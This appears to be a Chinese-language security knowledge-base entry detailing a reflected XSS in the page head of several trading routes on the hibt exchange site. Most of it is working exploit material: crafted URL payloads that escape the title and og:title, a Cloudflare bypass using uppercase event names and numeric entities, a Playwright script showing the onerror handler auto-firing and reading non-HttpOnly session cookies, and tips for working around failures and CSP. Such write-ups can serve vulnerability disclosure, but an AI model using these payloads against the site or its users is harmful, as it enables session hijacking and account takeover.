# hibt 前台 SSR 交易页 head 中 title / og:title 路径段未转义 → 反射型 output encoding validation（自动触发）

## 结论

除已入库的 `/coinnews/<prefix>-<id>`（href 属性注入，需悬停，见 kb id=1211）外，hibt 前台**同一套 SSR 模板**在下列路由把路径段原样拼进 `<head>` 的 `<title>` 与 `<meta property="og:title" content="...">`：

```
/quotes/:symbol
/quotes/:coin/:unit
/trade/:coin-:unit
/futures/:coin-:unit
/options/:coin-:unit
/tradFi/:coin-:unit
/options/sim/:coin-:unit
```

关键不对称：**同一页面的 body 文本正确转义**（`zzqx&quot; zz=&#39;1 / &lt;zq&gt;`），只有 head 里的 title / meta 属性是原始拼接。因此用 `%22` 闭合属性、`%3E` 逃出 `<title>` 的 RCDATA 上下文，即可注入任意标签；`<img src=x ONERROR=...>` 在图片加载失败时**自动触发**，无需用户交互。

Cloudflare 只拦小写事件名与脚本标签，大写事件名 + HTML 数字实体即可 200 放行并原样落地。

会话影响：`bget_token` / `bget_key`（30 天会话票据，非 HttpOnly，实测 `document.cookie` 可读）可被注入脚本读出外带 → 会话获取 / 账号接管；管理员被钓鱼即通向后台会话。

## 前置条件

- 无需账号 / Cookie / 自定义头，匿名 GET 即触发。
- 受害者用浏览器打开构造 URL（img onerror 自带触发，零交互）。
- 目标为 hibt 系 SSR 前台，Cloudflare 前置。
- 目标会话 cookie 非 HttpOnly（决定了能否读 cookie 外带）。

## Step 0 基线（确认 SSR + symbol 进 head）

```
GET /quotes/BTC HTTP/1.1
Host: www.hibt.com
User-Agent: $ARTEX_UA
```

→ `HTTP/1.1 200`，383573B：

```html
<title>BTC Price Today | BTC Market Data &amp; Chart - HiBT</title>
<meta property="og:title" content="BTC Price Today ...">
```

## Step 1 证明 head 未转义（属性上下文 + RCDATA 上下文双突破）

```
GET /quotes/zzqx%22%3E%3Cimg%20src%3Dx%20ONERROR%3D%22%26%23x6e%3B%26%23x61%3B%26%23x6d%3B%26%23x65%3B%3D3%22%3E HTTP/1.1
Host: www.hibt.com
```

→ `HTTP/1.1 200`，385750B：

```html
<meta property="og:title" content="zzqx"><img src=x ONERROR="&#x6e;&#x61;&#x6d;&#x65;=3"> Price Today ...>
<title>zzqx"><img src=x ONERROR="&#x6e;&#x61;&#x6d;&#x65;=3"> Price Today ...</title>
```

良性对照（只断结构、不执行）：

```
GET /quotes/zzqx%22%3E%3Cb%3Ezzzz%3C%2Fb%3E
→ content="zzqx"><b>zzzz</b> ...
```

同页 body 文本仍为 `zzqx&quot; zz=&#39;1 / &lt;zq&gt;` —— 证明是模板局部漏转义，不是整页不转义。

## Step 2 Cloudflare 边界与绕过

| 载荷形态 | 结果 |
|---|---|
| 小写 `onerror=` / `onfocus=` / `<script>` / `<iframe srcdoc>` | 403，Cloudflare "Sorry, you have been blocked"（5657B） |
| 大写 `ONERROR=` + 事件值全用 `&#xNN;` 数字实体 | 200，原样落地 |

事件值里的 JS 字母（`name`、`document.cookie` 等）全部写成数字实体，实体前缀 `x` 被服务端 `toUpperCase` 成 `X` 仍合法：

```
name  = &#x6e;&#x61;&#x6d;&#x65;
= .   = &#x3D;
```

## Step 3 真实浏览器：自动执行 + 读会话 cookie

Playwright + Chrome headless，打开 Step 1 的 URL（上下文预置测试 cookie 便于判据）：

```js
const { chromium } = require('playwright');
const b = await chromium.launch({ executablePath: '/usr/bin/google-chrome' });
const ctx = await b.newContext();
await ctx.addCookies([
  { name:'bget_token', value:'TESTTOKEN_27960', domain:'www.hibt.com', path:'/' },
  { name:'bget_key',   value:'TESTKEY_27960',   domain:'www.hibt.com', path:'/' },
]);
const p = await ctx.newPage();
const resp = await p.goto(URL);
console.log(resp.status());                       // 200
console.log(await p.evaluate(() =>
  [...document.querySelectorAll('img')].map(i => ({ outer: i.outerHTML, name: i.getAttribute('name') }))
));
```

实测输出：

```
STATUS 200
DOM: <img src="x" onerror="name=document.cookie"
          name="bget_token=TESTTOKEN_27960; bget_key=TESTKEY_27960; _ga=...">
```

→ `onerror` 在 `www.hibt.com` 源内**自动执行**（img 加载失败即触发），`name` 属性被写入同源 cookie 值，证明会话票据可被脚本读取。

`/futures/zzqx%22%3E%3Cimg ...%3E-usdt` 同样 200 且浏览器内自动触发：

```
HTTP/1.1 200, 402672B
<IMG SRC=X ONERROR="&#X6E;...=&#X64;...">   # 输入被 toUpperCase，实体仍可解码
→ img name="bget_token=TESTTOKEN_27960"
```

## Step 4 同族路由批量验证（同一 payload 换路径段）

以下路由均 200 且原样反射 `<img ... ONERROR>`：

```
/quotes/:symbol
/quotes/:coin/:unit
/trade/:coin-:unit
/futures/:coin-:unit
/options/:coin-:unit
/tradFi/:coin-:unit
/options/sim/:coin-:unit
```

注意模板会在路径段后追加 `-<unit>`（如 `-USDT`）或 `/USDT`，payload 结尾用 `%3E` 自闭合即可，不必留额外收尾属性。

## 判据汇总

| 步骤 | 成立标志 |
|---|---|
| Step 0 | 200 且 `<title>` / `og:title` 含 symbol |
| Step 1 | 源码出现 `content="zzqx"><img src=x ONERROR="&#x6e;...">`（未被 `&quot;` 转义） |
| Step 2 | 小写事件名 403、大写 + 实体 200 |
| Step 3 | 浏览器内 img `onerror` 为 function、`name` 属性 = `document.cookie` 内容 |
| Step 4 | 其余 SSR 交易路由同 payload 均 200 且反射一致 |

## 常见失败原因

- **只测 body 就下结论**：body 文本确实转义了（`&quot;`/`&lt;`），漏转义只在 head 的 title/meta。必须 `grep og:title`。
- **小写事件名被 Cloudflare 403**：改 `ONERROR`/`ONFOCUS`，事件值用 `&#xNN;` 数字实体；也不要用 `<script>`、`<iframe srcdoc>`。
- **toUpperCase 破坏小写字母**：部分路由（如 `/futures`）会大写整段，实体前缀 `x→X` 仍合法；不要用 `&name;` 之类含小写字母的命名实体。
- **代理假阴性**：本地有 http_proxy 时先 `curl --noproxy '*'` 取基线，否则可能拿到代理页/CF 挑战页。
- **以为需要交互**：本条是 `<img onerror>`，打开页面即触发；`/coinnews` 那条（kb 1211）才是 hover 触发，别混用判据。
- **有 CSP 时**：脚本仍可执行（改 DOM 标志证明），但外带需另找同源跳板；先 `curl -D-` 看响应头。

## 与已有条目的关系

- kb id=1211（`hibt-coinnews-symbol-href-attribute-injection-entity-bypass`）：`/coinnews` 资讯页 href 属性注入，`onmouseover` 需鼠标悬停。
- 本条：head title / og:title 的标签逃逸，`img ONERROR` 自动触发，覆盖 7 条交易类 SSR 路由。同一产品、同一绕过手法（大写 + 数字实体），**反射位与触发方式不同**，故独立成条。
